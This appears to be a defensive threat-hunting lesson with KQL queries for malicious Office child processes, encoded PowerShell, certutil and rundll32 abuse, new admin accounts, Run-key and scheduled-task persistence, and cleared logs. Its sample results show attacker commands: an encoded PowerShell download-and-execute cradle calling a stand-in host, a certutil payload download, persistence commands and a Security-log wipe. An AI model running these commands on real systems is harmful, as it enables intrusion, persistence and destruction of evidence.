---
title: Hunting processes and persistence
group: Threat hunting
summary: Queries for Office apps starting shells, encoded PowerShell, living-off-the-land tools like certutil and rundll32, discovery commands, process trees, new accounts and admins, scheduled tasks, Run keys and cleared logs.
---
Once attackers are in, they run things. Process logs (`DeviceProcessEvents` from Defender, or event 4688 in `SecurityEvent`) show every program that started, its command line and its parent, which is enough to catch most of what follows.

## Office starting a shell (T1566, T1204)

Word, Excel and Outlook have no business starting PowerShell or a command prompt. When they do, it's usually a malicious document:

```kql
let office = dynamic(["winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe", "onenote.exe"]);
let shells = dynamic(["powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe"]);
DeviceProcessEvents
| where InitiatingProcessFileName in~ (office) and FileName in~ (shells)
| project Timestamp, DeviceName, AccountName, Parent = InitiatingProcessFileName, FileName, ProcessCommandLine
```

```text
Timestamp            | DeviceName             | AccountName | Parent      | FileName       | ProcessCommandLine
---------------------+------------------------+-------------+-------------+----------------+------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------
2026-12-10T14:21:26Z | ws-07.corp.example.org | hana        | WINWORD.EXE | powershell.exe | powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAcwA6AC8ALwBjAGQAbgAtAHUAcABkAGEAdABlAC4AZQB4AGEAbQBwAGwAZQAuAG4AZQB0AC8AYQAnACkA
(1 row)
```

## Encoded and hidden PowerShell (T1059.001, T1027)

`-enc` (or any prefix of `-EncodedCommand`), `-w hidden` and `-nop` together are a strong signal. Decode the command so you can read it (see [parsing strings](/kql-reference/parsing-strings)):

```kql
DeviceProcessEvents
| where FileName in~ ("powershell.exe", "pwsh.exe")
| where ProcessCommandLine matches regex @"(?i)\s-e(nc|ncodedcommand|ncodedc)?\s"
| extend Encoded = extract(@"(?i)\s-e\w*\s+([A-Za-z0-9+/=]{20,})", 1, ProcessCommandLine)
| extend Decoded = replace_string(base64_decode_tostring(Encoded), "\0", "")
| project Timestamp, DeviceName, AccountName, Decoded
```

```text
Timestamp            | DeviceName             | AccountName | Decoded
---------------------+------------------------+-------------+----------------------------------------------------------------------------------
2026-12-10T14:21:26Z | ws-07.corp.example.org | hana        | IEX (New-Object Net.WebClient).DownloadString('https://cdn-update.example.net/a')
(1 row)
```

## Living off the land (T1105, T1218)

Attackers prefer tools Windows already has, because they're signed and allowed. A few with well-known abuses:

| Tool | Abuse to look for |
|---|---|
| `certutil.exe` | `-urlcache` or `-decode`: downloading or unpacking files |
| `rundll32.exe` | running a DLL from a user folder (`AppData`, `Temp`, `ProgramData`) |
| `regsvr32.exe` | `/i:http...` (scriptlets from the internet) |
| `mshta.exe` | running `.hta` files or `javascript:` |
| `bitsadmin.exe` | `/transfer`: downloads |

```kql
DeviceProcessEvents
| where (FileName =~ "certutil.exe" and ProcessCommandLine has_any ("urlcache", "decode"))
     or (FileName =~ "rundll32.exe" and ProcessCommandLine has_any ("AppData", "Temp", "ProgramData"))
     or (FileName =~ "regsvr32.exe" and ProcessCommandLine has "http")
| project Timestamp, DeviceName, AccountName, FileName, ProcessCommandLine
```

```text
Timestamp            | DeviceName             | AccountName | FileName     | ProcessCommandLine
---------------------+------------------------+-------------+--------------+----------------------------------------------------------------------------------------------------------
2026-12-10T14:21:47Z | ws-07.corp.example.org | hana        | certutil.exe | certutil.exe -urlcache -split -f https://cdn-update.example.net/a.dll C:\Users\hana\AppData\Roaming\a.dll
2026-12-10T14:22:10Z | ws-07.corp.example.org | hana        | rundll32.exe | rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start
(2 rows)
```

## Discovery commands (T1033, T1482, T1087)

After landing, attackers ask "who am I, what is this network?". One discovery command is normal admin work; several from one parent within minutes is a pattern:

```kql
let discovery = dynamic(["whoami.exe", "nltest.exe", "net.exe", "net1.exe", "ipconfig.exe", "systeminfo.exe", "quser.exe", "arp.exe"]);
DeviceProcessEvents
| where FileName in~ (discovery)
| summarize Commands = make_set(ProcessCommandLine), Count = count(), First = min(Timestamp)
    by DeviceName, InitiatingProcessFileName, Window = bin(Timestamp, 10m)
| where Count >= 2
```

```text
DeviceName             | InitiatingProcessFileName | Window               | Commands                                           | Count | First
-----------------------+---------------------------+----------------------+----------------------------------------------------+-------+---------------------
ws-07.corp.example.org | rundll32.exe              | 2026-12-10T14:20:00Z | ["whoami.exe /groups","nltest.exe /domain_trusts"] |     2 | 2026-12-10T14:23:07Z
(1 row)
```

## Walking a process tree

Every process row names its parent (`InitiatingProcessFileName`, `InitiatingProcessId`). To see the tree around a suspicious process, list every process on the same device in a short window around it:

```kql
let device = "ws-07.corp.example.org";
let start = datetime(2026-12-10 14:15);
DeviceProcessEvents
| where DeviceName == device and Timestamp between (start .. start + 15m)
| project Timestamp, ProcessId, FileName, ParentId = InitiatingProcessId, Parent = InitiatingProcessFileName
| sort by Timestamp asc
```

```text
Timestamp            | ProcessId | FileName       | ParentId | Parent
---------------------+-----------+----------------+----------+---------------
2026-12-10T14:18:07Z |     20942 | OUTLOOK.EXE    |     1496 | explorer.exe
2026-12-10T14:21:07Z |     20950 | WINWORD.EXE    |    20942 | OUTLOOK.EXE
2026-12-10T14:21:26Z |     20981 | powershell.exe |    20950 | WINWORD.EXE
2026-12-10T14:21:47Z |     21007 | certutil.exe   |    20981 | powershell.exe
2026-12-10T14:22:10Z |     21034 | rundll32.exe   |    20981 | powershell.exe
2026-12-10T14:22:37Z |     21059 | reg.exe        |    20981 | powershell.exe
2026-12-10T14:23:07Z |     21093 | whoami.exe     |    21034 | rundll32.exe
2026-12-10T14:23:21Z |     21101 | nltest.exe     |    21034 | rundll32.exe
(8 rows)
```

Read it as a tree by matching each `ParentId` to an earlier `ProcessId`. Process IDs are reused over time, so always keep the device and a tight time window in the filter.

## New accounts and new admins (T1136, T1098)

On Windows servers, event 4720 is a new local account and 4732 is a member added to a local group. Both together, close in time, is how attackers keep a way back in:

```kql
SecurityEvent
| where EventID in (4720, 4732)
| project TimeGenerated, Computer, EventID, By = SubjectUserName, TargetAccount, MemberName
| sort by TimeGenerated asc
```

```text
TimeGenerated        | Computer                  | EventID | By          | TargetAccount          | MemberName
---------------------+---------------------------+---------+-------------+------------------------+---------------------
2026-12-12T01:19:15Z | SRV-DB01.corp.example.org |    4720 | backupadmin | SRV-DB01\svc-backup2   |
2026-12-12T01:19:49Z | SRV-DB01.corp.example.org |    4732 | backupadmin | Builtin\Administrators | SRV-DB01\svc-backup2
(2 rows)
```

## Scheduled tasks and Run keys (T1053.005, T1547.001)

The two most common ways to survive a reboot:

```kql
union
    (SecurityEvent | where EventID == 4698 | project Time = TimeGenerated, Host = Computer, How = "scheduled task", Detail = TaskName),
    (SecurityEvent | where EventID == 4688 and NewProcessName endswith @"\schtasks.exe" and CommandLine has "/create" | project Time = TimeGenerated, Host = Computer, How = "schtasks /create", Detail = CommandLine),
    (DeviceRegistryEvents | where RegistryKey has @"\CurrentVersion\Run" and InitiatingProcessFileName !in~ ("ms-teams.exe", "onedrive.exe") | project Time = Timestamp, Host = DeviceName, How = "Run key", Detail = strcat(RegistryValueName, " = ", RegistryValueData))
| sort by Time asc
```

```text
Time                 | Host                      | How              | Detail
---------------------+---------------------------+------------------+-----------------------------------------------------------------------------------------------------
2026-12-10T14:22:37Z | ws-07.corp.example.org    | Run key          | OneDriveSync = rundll32.exe C:\Users\hana\AppData\Roaming\a.dll,Start
2026-12-12T01:20:48Z | SRV-DB01.corp.example.org | schtasks /create | schtasks /create /tn "Windows Update Helper" /tr "C:\ProgramData\updhelp.exe" /sc onlogon /ru SYSTEM
2026-12-12T01:20:49Z | SRV-DB01.corp.example.org | scheduled task   | \Windows Update Helper
(3 rows)
```

The `!in~` list is an **allow list** of programs that legitimately add themselves to Run keys in this company. Build yours by looking at what's normal first (`summarize count() by InitiatingProcessFileName`), and keep it short.

## Cleared logs (T1070.001)

Clearing the Security log (event 1102) is almost never legitimate on a server, and it's one of the highest-value alerts you can have:

```kql
SecurityEvent
| where EventID == 1102 or (EventID == 4688 and CommandLine has_all ("wevtutil", "cl"))
| project TimeGenerated, Computer, EventID, Account, CommandLine
```

```text
TimeGenerated        | Computer                  | EventID | Account          | CommandLine
---------------------+---------------------------+---------+------------------+---------------------
2026-12-12T01:21:58Z | SRV-DB01.corp.example.org |    4688 | CORP\backupadmin | wevtutil cl Security
2026-12-12T01:21:59Z | SRV-DB01.corp.example.org |    1102 | CORP\backupadmin |
(2 rows)
```

Notice that the 1102 event itself survives: it's written *after* the log is cleared, and a SIEM like Sentinel has already copied the earlier events. Clearing the log on the machine doesn't clear them in KQL.

The [K3](/tracks/kql-hunting/k03-a-server-break-in) and [K4](/tracks/kql-hunting/k04-from-phishing-to-beacon) lessons of the track investigate these from start to finish.
